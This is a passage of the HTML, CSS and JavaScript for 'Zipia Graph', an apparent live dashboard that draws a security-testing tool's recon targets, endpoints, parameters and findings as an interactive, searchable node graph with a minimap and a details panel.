  .fgrid { display: grid; grid-template-columns: repeat(auto-fit, minmax(170px, 1fr)); gap: 8px; margin-top: 14px; }
  .fkv { background: var(--panel-2); border: 1px solid var(--line); border-radius: 9px; padding: 8px 10px; }
  .fkv .k { font-size: 9.5px; text-transform: uppercase; letter-spacing: .08em; color: var(--muted); font-weight: 700; }
  .fkv .v { font-size: 12px; margin-top: 2px; overflow-wrap: anywhere; }
  .factions { display: flex; gap: 8px; margin-top: 16px; }
  .show-panel #canvas, .show-panel .toolbar, .show-panel .hud-hint, .show-panel .minimap, .show-panel .empty-state, .show-panel .inspector { display: none !important; }
  @media (max-width: 900px) {
    .shell { grid-template-columns: minmax(0, 1fr); }
    aside { position: absolute; left: 0; top: 64px; bottom: 0; width: min(300px, 86vw); transform: translateX(-105%); transition: transform .2s ease; box-shadow: var(--shadow); }
    aside.open { transform: translateX(0); }
    .scrim.show { display: block; position: fixed; inset: 64px 0 0; background: rgba(0, 0, 0, .35); z-index: 7; }
    .menu-btn { display: inline-flex; }
    .target-chip { display: none; }
    .stat-chip { display: none; }
    .hud-hint { display: none; }
    .minimap { width: 132px; height: 90px; }
    .inspector { top: auto; bottom: 12px; left: 12px; right: 12px; width: auto; max-height: 48vh; transform: translateY(calc(100% + 24px)); }
    .inspector.open { transform: translateY(0); }
  }
</style>
</head>
<body>
<header>
  <button class="menu-btn" id="menu-btn" aria-label="Toggle filters">&#9776;</button>
  <div class="brand-mark">Z</div>
  <div class="brand-text"><strong>Zipia Graph</strong><span>Live recon, coverage and findings map</span></div>
  <div class="target-chip" title="__TARGET__">__TARGET__</div>
  <nav class="top-tabs" id="top-tabs" aria-label="Views">
    <button data-view="graph" class="active">Graph</button>
    <button data-view="findings">Findings</button>
    <button data-view="coverage">Coverage</button>
    <button data-view="activity">Activity</button>
  </nav>
  <div class="header-spacer"></div>
  <span class="stat-chip" id="stats-pill">0 nodes</span>
  <span class="live-chip"><span class="live-dot"></span><span id="live-label">LIVE</span></span>
</header>
<div class="shell">
  <aside id="sidebar">
    <div>
      <h3>Search</h3>
      <div class="search-wrap">
        <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="11" cy="11" r="7"></circle><path d="m20 20-3.5-3.5"></path></svg>
        <input class="search" id="search" placeholder="Find endpoint, parameter, finding..." autocomplete="off">
      </div>
    </div>
    <div>
      <h3>Node types</h3>
      <div class="filter-list" id="legend"></div>
    </div>
    <div>
      <h3>Edges</h3>
      <div id="edge-keys"></div>
    </div>
    <div class="side-card sidebar-footer">
      <strong>Live view</strong><br>
      Graph updates while Zipia runs. Click a card for details. Scroll to zoom, drag to pan.
    </div>
  </aside>
  <div class="scrim" id="scrim"></div>
  <main id="stage">
    <svg id="canvas" xmlns="http://www.w3.org/2000/svg" role="img" aria-label="Zipia exploration graph">
      <defs id="defs"></defs>
      <g id="viewport">
        <g id="edges"></g>
        <g id="nodes"></g>
      </g>
    </svg>
    <div class="empty-state" id="empty-state"><strong>Waiting for recon</strong><span>The graph will populate when mapping starts.</span></div>
    <div class="toolbar" aria-label="Graph controls">
      <button id="zoom-in" title="Zoom in" aria-label="Zoom in">+</button>
      <button id="zoom-out" title="Zoom out" aria-label="Zoom out">-</button>
      <button id="fit" title="Fit graph" aria-label="Fit graph">FIT</button>
    </div>
    <div class="hud-hint">Drag to pan / scroll to zoom / click a node for details</div>
    <div class="minimap" title="Minimap - click to jump">
      <svg id="minimap-svg" viewBox="0 0 200 120" preserveAspectRatio="xMidYMid meet"></svg>
    </div>
    <section class="inspector" id="inspector" aria-live="polite">
      <div class="inspector-head">
        <span class="badge-dot" id="ins-dot"></span>
        <div><h4 id="ins-title">Node</h4><small id="ins-type">node</small></div>
        <button class="icon-btn" id="ins-close" aria-label="Close details">&times;</button>
      </div>
      <div class="inspector-tags" id="ins-tags"></div>
      <dl class="kv-grid" id="ins-kv"></dl>
      <pre class="json-box" id="ins-json"></pre>
    </section>
    <section class="view-panel" id="view-findings">
      <h2>Findings</h2>
      <p class="sub" id="findings-sub">Live findings streamed from Zipia's backend API.</p>
      <div id="findings-list"></div>
    </section>
    <section class="view-panel" id="view-coverage">
      <h2>Coverage</h2>
      <p class="sub">Recon surface, tested coverage and graph composition.</p>
      <div class="cards-grid" id="coverage-cards"></div>
      <div id="coverage-summary"></div>
    </section>
    <section class="view-panel" id="view-activity">
      <h2>Activity</h2>
      <p class="sub">Server events from the live backend, newest first.</p>
      <div id="activity-list"></div>
    </section>
  </main>
</div>
<script id="graph-data" type="application/json">__GRAPH_DATA__</script>
<script>
(function(){
  const initial = JSON.parse(document.getElementById('graph-data').textContent || '{}');
  const TYPE_COLORS = {
    goal: 'var(--n-goal)', intent: 'var(--n-intent)', fact: 'var(--n-fact)', finding: 'var(--n-finding)', identity: 'var(--n-identity)', endpoint: 'var(--n-endpoint)', parameter: 'var(--n-parameter)', response: 'var(--n-response)', observation: 'var(--n-observation)', resource: 'var(--n-resource)', sequence: 'var(--n-sequence)', node: 'var(--n-node)'
  };
  const EDGE_COLORS = {
    spawns: '#525252', derived_from: '#8a8a8a', yields: '#6b6b6b', proves: '#262626',
    injects_into: '#6b6b6b', can_request: '#525252', baseline_response: '#a3a3a3',
    fuzzed_with: '#8a8a8a', reveals_resource: '#737373', confirmed_finding: '#262626',
    observed_feedback: '#7a7a7a', probe: '#999999'
  };
  const NODE_W = 260, NODE_H = 104, GAP_X = 116, GAP_Y = 30;
  const state = {
    data: initial, hidden: new Set(), search: '', selected: null,
    transform: {x: 60, y: 80, k: 1}, dragging: false, dragStart: null, fitted: false,
    posCache: {}, layoutSig: '', userInteracted: false, nodeDrag: null, suppressClick: false
  };
  const $ = id => document.getElementById(id);
  const svg = $('canvas'), viewport = $('viewport'), edgesEl = $('edges'), nodesEl = $('nodes'), defsEl = $('defs');
  const stage = $('stage'), legendEl = $('legend'), edgeKeysEl = $('edge-keys');
  const inspector = $('inspector'), searchEl = $('search'), statsPill = $('stats-pill');
  const emptyEl = $('empty-state'), minimap = $('minimap-svg');
  const nodeById = new Map();
  let layout = {pos:{}, width:0, height:0};
  let lastEdgeColors = [];

  function esc(v){ return String(v == null ? '' : v).replace(/[&<>"']/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c])); }
  function short(s, n){ s = String(s == null ? '' : s); return s.length > n ? s.slice(0, n - 1) + '...' : s; }
  function typeColor(t){ return TYPE_COLORS[t] || TYPE_COLORS.node; }
  function edgeColor(t){
    const low = String(t || '');
    if (EDGE_COLORS[low]) return EDGE_COLORS[low];
    if (low.includes('hypothesis') || low.includes('shared') || low.includes('producer')) return '#7a7a7a';
    return '#999999';
  }
  function isDashed(t){ const low = String(t || ''); return low.includes('hypothesis') || low.includes('shared') || low.includes('producer'); }
  function riskClass(score){
    if (score >= 7) return 'risk-high';
    if (score >= 4) return 'risk-med';
    return 'risk-low';
  }
  function visibleSet(){
    const q = state.search.trim().toLowerCase();
    const ids = new Set();
    for (const n of state.data.nodes || []) {
      if (state.hidden.has(n.type)) continue;
      if (q && !(String(n.label).toLowerCase().includes(q) || String(n.id).toLowerCase().includes(q) || (n.risk_tags || []).some(t => String(t).toLowerCase().includes(q)))) continue;
      ids.add(n.id);
    }
    return ids;
  }
  function structureSig(){
    const nodes = (state.data.nodes || []).map(n => `${n.id}:${n.type}`).sort().join(',');
    const edges = (state.data.edges || []).map(e => `${e.from}>${e.to}:${e.type}`).sort().join(',');
    return nodes + '|' + edges;
  }
  function computeLayout(){
    const nodes = state.data.nodes || [];
    const edges = (state.data.edges || []).filter(e => nodeById.has(e.from) && nodeById.has(e.to));
    const BASE = {goal:0, intent:1, fact:2, finding:3, identity:4, endpoint:5, parameter:6, response:7, observation:8, resource:9, sequence:10};
    const order = {goal:0, intent:1, fact:2, finding:3, identity:4, endpoint:5, parameter:6, response:7, observation:8, resource:9, sequence:10};
    const rankOf = n => BASE[n.type] ?? 4;
    if (!nodes.length) { state.posCache = {}; return {pos:{}, width:0, height:0}; }
    const hash = s => { let h = 2166136261; for (let i = 0; i < s.length; i++) { h ^= s.charCodeAt(i); h = Math.imul(h, 16777619); } return h >>> 0; };
    const STEP_X = NODE_W + 84, STEP_Y = NODE_H + 34;
    const needX = NODE_W + 64, needY = NODE_H + 28;
    // Layer assignment from node type (goal left -> intent -> fact -> finding right),
    // with forward-edge refinement only (back-edges like finding -> goal proves are ignored).
    const layer = {};
    nodes.forEach(n => { layer[n.id] = rankOf(n); });
    const layerGroups = {};
    nodes.forEach(n => { (layerGroups[layer[n.id]] ||= []).push(n); });
    const layerKeys = Object.keys(layerGroups).map(Number).sort((a,b)=>a-b);
    const layerArrays = layerKeys.map(L => layerGroups[L].sort((a,b) =>
      (order[a.type] ?? 9) - (order[b.type] ?? 9) ||
      String(a.label).localeCompare(String(b.label)) ||
      String(a.id).localeCompare(String(b.id))
    ));
    const stageW = Math.max(640, stage.clientWidth || 1000);
    const stageH = Math.max(420, stage.clientHeight || 700);
    const maxCount = Math.max(1, ...layerArrays.map(a => a.length));
    // Pick row packing that maximises the auto-fit scale for the current viewport.
    let rowsPerCol = Math.min(maxCount, 8);
    let bestScale = -1;
    for (let R = 1; R <= Math.min(maxCount, 18); R++) {
      const cols = layerArrays.reduce((sum, arr) => sum + Math.max(1, Math.ceil(arr.length / R)), 0);
      const rows = Math.min(maxCount, R);
      const width = cols * STEP_X;
      const height = rows * STEP_Y;
      const scale = Math.min((stageW - 60) / Math.max(1, width), (stageH - 60) / Math.max(1, height));
      if (scale > bestScale + 1e-6) { bestScale = scale; rowsPerCol = R; }
    }
    // Initial grid anchors: each layer wraps into balanced columns, each column centred vertically.
    const anchorX = {}, anchorY = {}, cx = {}, cy = {}, vx = {}, vy = {};
    const prev = state.posCache || {};
    let col = 0;
    for (const arr of layerArrays) {
      const nChunks = Math.max(1, Math.ceil(arr.length / rowsPerCol));
      const baseSize = Math.floor(arr.length / nChunks);
      const extra = arr.length % nChunks;
      let offset = 0;
      for (let c = 0; c < nChunks; c++) {
        const size = baseSize + (c < extra ? 1 : 0);
        const chunk = arr.slice(offset, offset + size);
        offset += size;
        const totalH = chunk.length * NODE_H + Math.max(0, chunk.length - 1) * (STEP_Y - NODE_H);
        const startY = -totalH / 2 + NODE_H / 2;
        const x = col * STEP_X + NODE_W / 2;
        chunk.forEach((n, idx) => {
          anchorX[n.id] = x;
          anchorY[n.id] = startY + idx * STEP_Y;
          const p = prev[n.id];
          if (p && Number.isFinite(p.x) && Number.isFinite(p.y)) {
            cx[n.id] = p.x + NODE_W / 2; cy[n.id] = p.y + NODE_H / 2;
          } else {
            cx[n.id] = anchorX[n.id]; cy[n.id] = anchorY[n.id];
          }
          vx[n.id] = 0; vy[n.id] = 0;
        });
        col++;
      }
    }
    const deg = {};
    nodes.forEach(n => { deg[n.id] = 0; });
    edges.forEach(e => { deg[e.from] = (deg[e.from] || 0) + 1; deg[e.to] = (deg[e.to] || 0) + 1; });
    const ITER = Math.max(140, Math.min(240, 120 + nodes.length * 2));
    const pushApart = (passes, strength) => {
      for (let pass = 0; pass < passes; pass++) {
        for (let i = 0; i < nodes.length; i++) {
          const a = nodes[i];
          for (let j = i + 1; j < nodes.length; j++) {
            const b = nodes[j];
            let dx = cx[a.id] - cx[b.id], dy = cy[a.id] - cy[b.id];
            if (Math.abs(dx) >= needX || Math.abs(dy) >= needY) continue;
            const ox = needX - Math.abs(dx), oy = needY - Math.abs(dy);
            if (ox / needX <= oy / needY) {
              const dir = dx > 0 ? 1 : (dx < 0 ? -1 : ((hash(a.id) % 2) ? 1 : -1));
              const push = (ox + 0.5) * 0.5 * strength * dir;
              cx[a.id] += push; cx[b.id] -= push;
            } else {
              const dir = dy > 0 ? 1 : (dy < 0 ? -1 : ((hash(b.id) % 2) ? 1 : -1));
              const push = (oy + 0.5) * 0.5 * strength * dir;
              cy[a.id] += push; cy[b.id] -= push;
            }
          }
        }
      }
    };
    for (let tick = 0; tick < ITER; tick++) {
      const alpha = Math.max(0.02, 1 - tick / ITER);
      const fx = {}, fy = {};
      nodes.forEach(n => { fx[n.id] = 0; fy[n.id] = 0; });
      // Many-body repulsion (weaker for leaves, like ARTEX d3-force's -60 vs -200).
      for (let i = 0; i < nodes.length; i++) {
        const a = nodes[i];
        const ra = rankOf(a);
        for (let j = i + 1; j < nodes.length; j++) {
          const b = nodes[j];
          const rb = rankOf(b);
          let dx = cx[a.id] - cx[b.id], dy = cy[a.id] - cy[b.id];
          let dist = Math.sqrt(dx * dx + dy * dy);
          if (dist < 1) {
            dx = ((hash(a.id + b.id) % 2) ? 1 : -1);
            dy = ((hash(b.id + a.id) % 2) ? 1 : -1);
            dist = Math.hypot(dx, dy);
          }
          const ux = dx / dist, uy = dy / dist;
          const strength = (ra >= 2 && rb >= 2) ? 0.75 : 1.0;
          const mag = Math.min(2.2, (9000 * strength) / Math.max(dist * dist, 6400)) * alpha;
          fx[a.id] += ux * mag; fy[a.id] += uy * mag;
          fx[b.id] -= ux * mag; fy[b.id] -= uy * mag;
        }
      }
      // Link springs: top-level goal edges longer, leaves shorter (like ARTEX's 120/60 split).
      for (const e of edges) {
        if (e.type === 'proves' || e.type === 'refutes') continue;
        const a = nodeById.get(e.from), b = nodeById.get(e.to);
        if (!a || !b || a.id === b.id) continue;
        const dx = cx[b.id] - cx[a.id], dy = cy[b.id] - cy[a.id];
        const dist = Math.sqrt(dx * dx + dy * dy) || 0.01;
        const rest = a.type === 'goal' ? STEP_X : (a.type === 'intent' ? STEP_X : STEP_X);
        const ux = dx / dist, uy = dy / dist;
        const delta = Math.max(-120, Math.min(150, dist - rest));
        const k = delta * 0.06 * alpha;
        const da = Math.max(1, deg[a.id]), db = Math.max(1, deg[b.id]);
        const wa = db / (da + db), wb = da / (da + db);
        fx[a.id] += ux * k * wa; fy[a.id] += uy * k * wa;
        fx[b.id] -= ux * k * wb; fy[b.id] -= uy * k * wb;
      }
      // Layered layout anchors keep the left-to-right flow and viewport packing while
      // force relaxation spreads nodes organically within their layer.
      for (const n of nodes) {
        fx[n.id] += (anchorX[n.id] - cx[n.id]) * 0.014 * alpha;
        fy[n.id] += (anchorY[n.id] - cy[n.id]) * 0.010 * alpha;
        vx[n.id] = (vx[n.id] || 0) * 0.58 + fx[n.id];
        vy[n.id] = (vy[n.id] || 0) * 0.58 + fy[n.id];
        const cap = 14;
        vx[n.id] = Math.max(-cap, Math.min(cap, vx[n.id]));
        vy[n.id] = Math.max(-cap, Math.min(cap, vy[n.id]));
        cx[n.id] += vx[n.id] * 0.55;
        cy[n.id] += vy[n.id] * 0.55;
      }
      pushApart(1, 0.85);
    }
    pushApart(14, 0.9);
    // Snap each row-packed column to a clean left-to-right column while keeping
    // the force-relaxed vertical spacing, so layers line up properly.
    nodes.forEach(n => { cx[n.id] = anchorX[n.id]; });
    pushApart(8, 0.9);
    let minX = Infinity, minY = Infinity;
    nodes.forEach(n => {
      minX = Math.min(minX, cx[n.id] - NODE_W / 2);
      minY = Math.min(minY, cy[n.id] - NODE_H / 2);
    });
    const pad = 36, pos = {}, cache = {};
    nodes.forEach(n => {
      const x = Math.round((cx[n.id] - NODE_W / 2 - minX + pad) * 10) / 10;
      const y = Math.round((cy[n.id] - NODE_H / 2 - minY + pad) * 10) / 10;
      pos[n.id] = {x, y};
      cache[n.id] = {x, y};
    });
    const width = Math.max(0, ...Object.values(pos).map(p => p.x + NODE_W)) + pad;
    const height = Math.max(0, ...Object.values(pos).map(p => p.y + NODE_H)) + pad;
    state.posCache = cache;
    return {pos, width, height};
  }
  function edgePath(a, b){
    const ay = a.y + NODE_H / 2, by = b.y + NODE_H / 2;
    const forward = b.x >= a.x;
    const x1 = forward ? a.x + NODE_W : a.x;
    const x2 = forward ? b.x : b.x + NODE_W;
    const bend = Math.max(52, Math.abs(x2 - x1) * 0.42);
    const c1 = x1 + (forward ? bend : -bend);
    const c2 = x2 + (forward ? -bend : bend);
    return {d:`M${x1},${ay} C${c1},${ay} ${c2},${by} ${x2},${by}`, mx:(x1+x2)/2, my:(ay+by)/2};
  }
  function uniqueEdgeColors(){
    const colors = new Set(Object.values(EDGE_COLORS));
    colors.add('#7a7a7a'); colors.add('#999999');
    for (const e of state.data.edges || []) colors.add(edgeColor(e.type));
    return [...colors];
  }
  function renderDefs(){
    lastEdgeColors = uniqueEdgeColors();
    defsEl.innerHTML = lastEdgeColors.map((c, i) =>
      `<marker id="arrow-${i}" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path d="M 0 0 L 10 5 L 0 10 z" style="fill:${c}"/></marker>`
    ).join('');
  }
  function arrowFor(color){
    const i = lastEdgeColors.indexOf(color);
    return `url(#arrow-${i >= 0 ? i : 0})`;
  }
  function renderGraph(){
    const nodes = state.data.nodes || [];
    const edges = state.data.edges || [];
    nodeById.clear();
    nodes.forEach(n => nodeById.set(n.id, n));
    const sig = structureSig();
    const layoutChanged = sig !== state.layoutSig || !layout || !layout.pos;
    if (layoutChanged) {
      layout = computeLayout();
      state.layoutSig = sig;
    }
    renderDefs();
    const visible = visibleSet();
    const q = state.search.trim().toLowerCase();
    const matched = id => {
      if (!q) return true;
      const n = nodeById.get(id);
      if (!n) return false;
      return String(n.label).toLowerCase().includes(q) || String(n.id).toLowerCase().includes(q) || (n.risk_tags || []).some(t => String(t).toLowerCase().includes(q));
    };
    const hasSelection = !!(state.selected && nodeById.has(state.selected));
    const connectedNodes = new Set();
    const connectedEdgeKeys = new Set();
    if (hasSelection) {
      for (const e of edges) {
        if (e.from === state.selected || e.to === state.selected) {
          connectedEdgeKeys.add(e);
          if (e.from !== state.selected) connectedNodes.add(e.from);
          if (e.to !== state.selected) connectedNodes.add(e.to);
        }
      }
    }
    const edgeParts = [];
    const hotEdgeParts = [];
    for (const e of edges) {
      const a = layout.pos[e.from], b = layout.pos[e.to];
      if (!a || !b) continue;
      const color = edgeColor(e.type);
      const p = edgePath(a, b);
      const hidden = !visible.has(e.from) || !visible.has(e.to);
      const dim = !hidden && q && !(matched(e.from) && matched(e.to));
      const dash = isDashed(e.type) ? ' stroke-dasharray="6 5"' : '';
      const conn = hasSelection && connectedEdgeKeys.has(e);
      const selFaded = hasSelection && !conn && !(
        (e.from === state.selected && e.to === state.selected)
      );
      const cls = `edge-group${hidden ? ' hidden' : ''}${dim ? ' dimmed' : ''}${conn ? ' connected' : (selFaded ? ' faded' : '')}`;
      const html = `<g class="${cls}"><path class="edge-path" d="${p.d}" stroke="${color}"${dash} marker-end="${arrowFor(color)}"><title>${esc(e.type)}: ${esc(e.label)}</title></path><text class="edge-label" x="${p.mx}" y="${p.my - 6}" text-anchor="middle">${esc(short(e.type, 26))}</text></g>`;
      (conn ? hotEdgeParts : edgeParts).push(html);
    }
    edgesEl.innerHTML = edgeParts.join('') + hotEdgeParts.join('');
    const nodeParts = [];
    for (const n of nodes) {
      const p = layout.pos[n.id];
      if (!p) continue;
      const hidden = !visible.has(n.id);
      const dim = !hidden && q && !matched(n.id);
      const color = typeColor(n.type);
      const selected = state.selected === n.id ? ' selected' : '';
      const related = hasSelection && state.selected !== n.id && connectedNodes.has(n.id) ? ' related' : '';
      const selFaded = hasSelection && state.selected !== n.id && !connectedNodes.has(n.id) ? ' faded' : '';
      const risk = n.extra && n.extra.risk_score != null ? Number(n.extra.risk_score) : null;
      const allTags = n.risk_tags || [];
      const shownTags = allTags.slice(0, 3);
      const extraCount = allTags.length - shownTags.length;
      const tags = shownTags.map(t => `<span class="node-tag">${esc(t)}</span>`).join('')
        + (extraCount > 0 ? `<span class="node-tag-more">+${extraCount}</span>` : '');
      const riskHtml = risk != null && !Number.isNaN(risk) ? `<span class="node-risk ${riskClass(risk)}">Risk ${esc(risk)}</span>` : '';
      const ariaLabel = `${n.type || 'node'}: ${n.label || n.id}`;
      nodeParts.push(`<g class="node-group${hidden ? ' hidden' : ''}${dim ? ' dimmed' : ''}${related}${selFaded}" data-id="${esc(n.id)}" transform="translate(${p.x},${p.y})"><foreignObject x="0" y="0" width="${NODE_W}" height="${NODE_H}"><div xmlns="http://www.w3.org/1999/xhtml" class="node-card${selected}" style="--c:${color}" role="button" tabindex="0" aria-pressed="${state.selected === n.id}" aria-label="${esc(ariaLabel)}"><span class="node-accent" style="background:${color}"></span><div class="node-head"><span class="dot" style="background:${color}"></span><span class="node-cat">${esc(short(n.type, 16))}</span>${riskHtml}</div><div class="node-title" title="${esc(n.label)}">${esc(n.label)}</div><div class="node-tags">${tags}</div></div></foreignObject></g>`);
    }
    nodesEl.innerHTML = nodeParts.join('');
    emptyEl.classList.toggle('show', nodes.length === 0);
    statsPill.textContent = `${nodes.length} nodes / ${edges.length} edges`;
    renderLegend();
    renderMinimapNodes();
    if (layoutChanged && !state.userInteracted) fit();
    else applyTransform();
  }
  function renderLegend(){
    const counts = {};
    for (const n of state.data.nodes || []) counts[n.type] = (counts[n.type] || 0) + 1;
    legendEl.innerHTML = Object.keys(counts).sort().map(t =>
      `<button class="filter-btn${state.hidden.has(t) ? ' off' : ''}" data-type="${esc(t)}" aria-pressed="${state.hidden.has(t) ? 'false' : 'true'}"><span class="dot" style="background:${typeColor(t)}"></span><span>${esc(t)}</span><span class="count">${counts[t]}</span></button>`
    ).join('');
    legendEl.querySelectorAll('button').forEach(b => b.addEventListener('click', () => {
      const t = b.getAttribute('data-type');
      if (state.hidden.has(t)) state.hidden.delete(t); else state.hidden.add(t);
      renderGraph();
    }));
    const edgeTypes = {};
    for (const e of state.data.edges || []) edgeTypes[e.type] = (edgeTypes[e.type] || 0) + 1;
    edgeKeysEl.innerHTML = Object.keys(edgeTypes).sort().map(t => {
      const c = edgeColor(t);
      const style = isDashed(t) ? `background:repeating-linear-gradient(90deg,${c} 0 5px,transparent 5px 8px)` : `background:${c}`;
      return `<div class="edge-key"><span class="line" style="${style}"></span><span>${esc(t)}</span><span class="count">${edgeTypes[t]}</span></div>`;
    }).join('');
  }
  function renderMinimapNodes(){
    const nodes = state.data.nodes || [];
    const w = Math.max(1, layout.width), h = Math.max(1, layout.height);
    const pad = 6, mw = 200, mh = 104;
    const k = Math.min((mw - pad * 2) / w, (mh - pad * 2) / h);
    const ox = (mw - w * k) / 2, oy = (mh - h * k) / 2;
    const mini = nodes.map(n => {
      const p = layout.pos[n.id]; if (!p) return '';
      if (state.hidden.has(n.type)) return '';
      return `<rect x="${ox + p.x * k}" y="${oy + p.y * k}" width="${Math.max(2, NODE_W * k)}" height="${Math.max(2, NODE_H * k)}" rx="1.5" style="fill:${typeColor(n.type)}" opacity=".75"/>`;
    }).join('');
    const vp = `<rect id="mini-view" x="0" y="0" width="0" height="0" fill="none" style="stroke:var(--ink)" stroke-width="2" rx="3"/>`;
    minimap.innerHTML = `<rect x="0" y="0" width="200" height="120" fill="transparent"/>${mini}${vp}`;
    minimap.onclick = ev => {
      const r = minimap.getBoundingClientRect();
      const x = (ev.clientX - r.left) / r.width * 200;
      const y = (ev.clientY - r.top) / r.height * 120;
      const gx = (x - ox) / k, gy = (y - oy) / k;
      state.transform.x = stage.clientWidth / 2 - gx * state.transform.k;
      state.transform.y = stage.clientHeight / 2 - gy * state.transform.k;
      state.fitted = true;
      applyTransform();
    };
  }
  function applyTransform(){
    viewport.setAttribute('transform', `translate(${state.transform.x},${state.transform.y}) scale(${state.transform.k})`);
    const vp = document.getElementById('mini-view');
    if (!vp || !layout.width || !layout.height) return;
    const w = Math.max(1, layout.width), h = Math.max(1, layout.height);
    const mw = 200, mh = 120, pad = 6;
    const k = Math.min((mw - pad * 2) / w, (mh - pad * 2) / h);
    const ox = (mw - w * k) / 2, oy = (mh - h * k) / 2;
    const sw = stage.clientWidth, sh = stage.clientHeight;
    const t = state.transform;
    const viewX = (-t.x / t.k), viewY = (-t.y / t.k);
    const viewW = sw / t.k, viewH = sh / t.k;
    vp.setAttribute('x', ox + Math.max(0, viewX) * k);
    vp.setAttribute('y', oy + Math.max(0, viewY) * k);
    vp.setAttribute('width', Math.min(w, viewW) * k);
    vp.setAttribute('height', Math.min(h, viewH) * k);
  }
  function fit(){
    const w = stage.clientWidth || 900, h = stage.clientHeight || 680;
    if (!layout.width || !layout.height) { state.transform = {x: 60, y: 60, k: 1}; state.fitted = true; applyTransform(); return; }
    const k = Math.min((w - 80) / Math.max(1, layout.width), (h - 80) / Math.max(1, layout.height), 1.2);
    state.transform.k = Math.max(0.12, k);
    state.transform.x = (w - layout.width * state.transform.k) / 2;
    state.transform.y = (h - layout.height * state.transform.k) / 2;
    state.fitted = true;
    applyTransform();
  }
  function zoomBy(factor, cx, cy){
    const mx = cx == null ? stage.clientWidth / 2 : cx;
    const my = cy == null ? stage.clientHeight / 2 : cy;
    const old = state.transform.k;
    const next = Math.max(0.08, Math.min(4, old * factor));
    state.transform.x = mx - (mx - state.transform.x) * next / old;
    state.transform.y = my - (my - state.transform.y) * next / old;
    state.transform.k = next;
    applyTransform();
  }
  function selectNode(id){
    const n = nodeById.get(id);
    if (!n) return;
    state.selected = id;
    inspector.classList.add('open');
    $('ins-dot').style.background = typeColor(n.type);
    $('ins-type').textContent = n.type || 'node';
    $('ins-title').textContent = n.label || n.id;
    const conn = [];
    for (const e of state.data.edges || []) {
      if (e.from === n.id) { const o = nodeById.get(e.to); conn.push(`&rarr; ${esc(e.type)}: ${esc(short((o && o.label) || e.to, 46))}`); }
      else if (e.to === n.id) { const o = nodeById.get(e.from); conn.push(`&larr; ${esc(e.type)}: ${esc(short((o && o.label) || e.from, 46))}`); }
    }
    $('ins-tags').innerHTML = (n.risk_tags || []).map(t => `<span class="tag">${esc(t)}</span>`).join('')
      + conn.slice(0, 8).map(c => `<span class="tag" style="border-color:var(--line-strong);color:var(--ink)">${c}</span>`).join('')
      + (conn.length > 8 ? `<span class="tag">+${conn.length - 8} more</span>` : '');
    const kv = { id: n.id, type: n.type, ...(n.extra || {}) };
    $('ins-kv').innerHTML = Object.keys(kv).slice(0, 10).map(k => `<dt>${esc(k)}</dt><dd>${esc(short(kv[k], 180))}</dd>`).join('');
    $('ins-json').textContent = JSON.stringify({ id: n.id, type: n.type, label: n.label, risk_tags: n.risk_tags || [], ...(n.extra || {}) }, null, 2);
    renderGraph();
  }
  nodesEl.addEventListener('click', ev => {
    if (state.suppressClick) { state.suppressClick = false; return; }
    const g = ev.target.closest('.node-group');
    if (g) selectNode(g.getAttribute('data-id'));
  });
  nodesEl.addEventListener('keydown', ev => {
    if (ev.key !== 'Enter' && ev.key !== ' ') return;
    const g = ev.target.closest('.node-group');
    if (!g) return;
    ev.preventDefault();
    selectNode(g.getAttribute('data-id'));
  });
  svg.addEventListener('wheel', ev => {
    ev.preventDefault();
    state.userInteracted = true;
    const r = svg.getBoundingClientRect();
    zoomBy(ev.deltaY < 0 ? 1.12 : 0.89, ev.clientX - r.left, ev.clientY - r.top);
  }, {passive:false});
  let dragRaf = 0;
  function scheduleNodeDragRender(){
    if (dragRaf) return;
    dragRaf = requestAnimationFrame(() => { dragRaf = 0; if (state.nodeDrag) renderGraph(); });
  }
  svg.addEventListener('mousedown', ev => {
    const ng = ev.target.closest('.node-group');
    if (ng) {
      const id = ng.getAttribute('data-id');
      const p = layout.pos[id];
      if (!p) return;
      state.nodeDrag = {id, startX: ev.clientX, startY: ev.clientY, px: p.x, py: p.y, moved: false};
      ev.preventDefault();
      return;
    }
    state.userInteracted = true;
    state.dragging = true;
    state.dragStart = {x: ev.clientX, y: ev.clientY, tx: state.transform.x, ty: state.transform.y};
    svg.classList.add('dragging');
  });
  window.addEventListener('mousemove', ev => {
    if (state.nodeDrag) {
      const d = state.nodeDrag;
      const dx = (ev.clientX - d.startX) / (state.transform.k || 1);
      const dy = (ev.clientY - d.startY) / (state.transform.k || 1);
      if (Math.abs(dx) + Math.abs(dy) > 2) d.moved = true;
      if (d.moved) {
        const p = layout.pos[d.id];
        if (p) {
          p.x = d.px + dx; p.y = d.py + dy;
          state.posCache[d.id] = {x: p.x, y: p.y};
          if (d.moved) state.userInteracted = true;
          scheduleNodeDragRender();
        }
      }
      return;
    }
    if (!state.dragging) return;
    state.transform.x = state.dragStart.tx + (ev.clientX - state.dragStart.x);
    state.transform.y = state.dragStart.ty + (ev.clientY - state.dragStart.y);
    applyTransform();
  });
  window.addEventListener('mouseup', () => {
    if (state.nodeDrag) {
      const d = state.nodeDrag;
      state.nodeDrag = null;
      state.suppressClick = true;
      setTimeout(() => { state.suppressClick = false; }, 50);
      if (d.moved) renderGraph();
      else selectNode(d.id);
      return;
    }
    state.dragging = false; svg.classList.remove('dragging');
  });
  $('zoom-in').onclick = () => zoomBy(1.2);
  $('zoom-out').onclick = () => zoomBy(0.83);
  $('fit').onclick = fit;
  $('ins-close').onclick = () => { inspector.classList.remove('open'); state.selected = null; renderGraph(); };
  searchEl.addEventListener('input', () => { state.search = searchEl.value; renderGraph(); });
  $('menu-btn').onclick = () => { $('sidebar').classList.toggle('open'); $('scrim').classList.toggle('show'); };
  $('scrim').onclick = () => { $('sidebar').classList.remove('open'); $('scrim').classList.remove('show'); };
  window.addEventListener('keydown', ev => {
    if (ev.key === 'Escape') { inspector.classList.remove('open'); $('sidebar').classList.remove('open'); $('scrim').classList.remove('show'); }
    if (ev.key === 'f' && !ev.metaKey && !ev.ctrlKey && document.activeElement !== searchEl) fit();
  });
  window.addEventListener('resize', () => {
    if (!state.data.nodes || !state.data.nodes.length) return;
    const oldPositions = Object.keys(layout.pos).length;
    if (!state.fitted) fit();
    applyTransform();
  });
  const APP = { activeView: 'graph', findings: [], coverage: null, activity: [] };
  async function apiJson(path){
    const r = await fetch(path, {cache:'no-store'});
    if (!r.ok) throw new Error('HTTP ' + r.status);
    return await r.json();
  }
  function setView(view){
